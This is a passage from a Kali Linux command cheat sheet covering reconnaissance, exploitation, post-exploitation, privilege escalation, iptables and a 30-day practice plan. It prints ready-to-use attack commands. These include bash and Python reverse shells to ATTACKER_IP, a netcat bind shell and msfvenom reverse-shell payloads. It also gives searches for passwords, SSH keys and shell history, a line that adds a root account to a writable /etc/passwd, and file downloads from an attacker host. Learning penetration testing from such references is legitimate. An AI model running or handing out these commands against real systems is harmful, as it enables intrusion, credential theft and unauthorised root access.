echo "48656c6c6f" | xxd -r -p
```

---

## 22. Security & Pentesting (Kali)

### Reconnaissance

```bash
# Passive recon
whois target.com
dig target.com ANY
nslookup -type=MX target.com
theHarvester -d target.com -b google

# Active recon
nmap -sn 192.168.1.0/24              # host discovery
nmap -sV -sC -p- -T4 192.168.1.1    # full scan
nmap --script=vuln 192.168.1.1      # vulnerability scan
```

### Exploitation Helpers

```bash
# Netcat listeners
nc -lvnp 4444                        # basic listener
nc -lvnp 4444 -e /bin/bash          # bind shell

# Reverse shell one-liners
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Upgrade shell to fully interactive
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Then: Ctrl+Z → stty raw -echo → fg → export TERM=xterm

# Generate payloads with msfvenom
msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f elf -o shell.elf
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f exe -o shell.exe
```

### Post-Exploitation

```bash
# System info
uname -a
cat /etc/os-release
cat /proc/version
hostname && id && whoami

# Network info
ip a && ip r
cat /etc/hosts
ss -tnlp

# Users and credentials
cat /etc/passwd
cat /etc/shadow         # needs root
cat /etc/sudoers

# Find interesting files
find / -name "*.txt" -o -name "*.conf" -o -name "*.log" 2>/dev/null | xargs grep -l "password" 2>/dev/null
find / -name "id_rsa" -o -name "*.pem" -o -name "*.key" 2>/dev/null
find / -name ".bash_history" 2>/dev/null | xargs cat 2>/dev/null
```

---

## 23. Privilege Escalation Recon

```bash
# Who am I
id && sudo -l

# Kernel version (check for exploits)
uname -r
searchsploit linux kernel $(uname -r)

# SUID binaries
find / -perm -4000 -type f 2>/dev/null
# Check findings at: https://gtfobins.github.io

# SGID binaries
find / -perm -2000 -type f 2>/dev/null

# World-writable files
find / -writable -not -path "/proc/*" -type f 2>/dev/null

# Cron jobs
cat /etc/crontab
ls -la /etc/cron.*
crontab -l

# Running services
ps auxf
systemctl list-units --type=service

# Network services on localhost
ss -tnlp | grep "127.0.0.1"

# Check PATH for hijacking
echo $PATH
ls -la /usr/local/bin /usr/local/sbin

# Check capabilities
getcap -r / 2>/dev/null

# Check /etc/passwd for writable
ls -la /etc/passwd
# If writable: echo 'hacker:$(openssl passwd -6 password):0:0:root:/root:/bin/bash' >> /etc/passwd

# NFS shares
cat /etc/exports
showmount -e localhost

# Docker escape check
id | grep docker
find / -name "docker.sock" 2>/dev/null
```

---

## 24. Firewall & iptables

### Commands

| Command | Description | Example |
|---|---|---|
| `iptables -L` | List rules | `iptables -L -n -v` |
| `iptables -A` | Append rule | `iptables -A INPUT -p tcp --dport 22 -j ACCEPT` |
| `iptables -D` | Delete rule | `iptables -D INPUT 1` |
| `iptables -F` | Flush all rules | `iptables -F` |
| `iptables-save` | Save rules | `iptables-save > rules.v4` |
| `iptables-restore` | Restore rules | `iptables-restore < rules.v4` |
| `nft` | Modern nftables | `nft list ruleset` |
| `ufw` | Uncomplicated Firewall | `ufw enable` |

### Real Examples

```bash
# View all firewall rules
iptables -L -n -v --line-numbers

# Allow SSH
iptables -A INPUT -p tcp --dport 22 -j ACCEPT

# Block an IP
iptables -A INPUT -s 192.168.1.100 -j DROP

# Allow established connections
iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT

# Block all incoming, allow outgoing (default policy)
iptables -P INPUT DROP
iptables -P FORWARD DROP
iptables -P OUTPUT ACCEPT

# Flush all rules (open firewall)
iptables -F

# Port forwarding
iptables -t nat -A PREROUTING -p tcp --dport 8080 -j REDIRECT --to-port 80

# Save rules permanently
iptables-save | sudo tee /etc/iptables/rules.v4
```

---

## 25. 30-Day Linux Mastery Practice Plan

### Week 1 — Foundation (Days 1–7)

| Day | Focus | Practice |
|---|---|---|
| 1 | Navigation | `pwd`, `ls`, `cd`, `tree`, `find` |
| 2 | File Operations | `cp`, `mv`, `rm`, `cat`, `less`, `head`, `tail` |
| 3 | Permissions | `chmod`, `chown`, `find -perm`, `getfacl` |
| 4 | Text Processing | `grep`, `cut`, `awk`, `sed`, `sort`, `uniq` |
| 5 | Processes | `ps`, `top`, `kill`, `lsof`, `strace` |
| 6 | Networking | `ip`, `ss`, `ping`, `dig`, `netstat` |
| 7 | Review | Combine everything in a script |

### Week 2 — Intermediate (Days 8–14)

| Day | Focus | Practice |
|---|---|---|
| 8 | Shell Scripting | Variables, loops, conditions, functions |
| 9 | SSH & Transfers | `ssh`, `scp`, `rsync`, `sftp`, port forwarding |
| 10 | Web Tools | `curl`, `wget`, `openssl`, HTTP servers |
| 11 | Archiving | `tar`, `zip`, `gzip`, `dd` |
| 12 | Users/Groups | `useradd`, `sudo -l`, `/etc/passwd`, `/etc/shadow` |
| 13 | Logs | `journalctl`, `auth.log`, `dmesg`, `aureport` |
| 14 | Review | Write a recon script using all above |

### Week 3 — Advanced (Days 15–21)

| Day | Focus | Practice |
|---|---|---|
| 15 | Nmap | Full port scan, scripts, OS detection |
| 16 | Packet Capture | `tcpdump`, `tshark`, analyze .pcap |
| 17 | Binary Analysis | `strings`, `xxd`, `file`, `readelf`, `objdump` |
| 18 | GDB | Debugging, breakpoints, registers, stack |
| 19 | Cryptography | Hashing, `openssl`, base64, `john` |
| 20 | Firewall | `iptables` rules, port forwarding |
| 21 | Review | CTF challenge combining all skills |

### Week 4 — Mastery (Days 22–30)

| Day | Focus | Practice |
|---|---|---|
| 22 | Priv Esc Recon | SUID, cron, sudo, capabilities |
| 23 | Exploitation | Reverse shells, netcat, socat |
| 24 | Web Exploitation | `curl` attacks, `sqlmap`, `gobuster` |
| 25 | Post-Exploitation | File hunting, credential search |
| 26 | Automation | Write full recon/enum script |
| 27 | Forensics | Log analysis, `dd` images, `strings` |
| 28 | Hardening | iptables, `chattr`, auditd setup |
| 29 | Full Simulation | Simulate full pentest on a local VM |
| 30 | Final Review | Re-check everything, fill gaps |

---

## ⚡ Quick Reference Cheat Sheet

```bash
# SYSTEM INFO
uname -a && id && whoami && hostname

# FIND SUID BINARIES
find / -perm -4000 -type f 2>/dev/null

# ACTIVE PORTS
ss -tnlp

# NETWORK INTERFACES
ip a && ip r

# LIVE LOG FOLLOW
tail -f /var/log/auth.log

# FULL PORT SCAN
nmap -sV -sC -p- -T4 TARGET

# REVERSE SHELL
bash -i >& /dev/tcp/ATTACKER/PORT 0>&1

# UPGRADE SHELL
python3 -c 'import pty;pty.spawn("/bin/bash")'

# DOWNLOAD FILE
wget http://ATTACKER/file -O /tmp/file
curl http://ATTACKER/file -o /tmp/file

# SERVE FILES
python3 -m http.server 8080

# HASH A FILE
sha256sum file && md5sum file

# BASE64
echo "text" | base64
echo "dGV4dA==" | base64 -d

# FIND PASSWORDS IN FILES
grep -ri "password" /var /etc /home 2>/dev/null
```

---

*Last updated: 2026 | Platform: Kali Linux | Level: Beginner → Advanced*
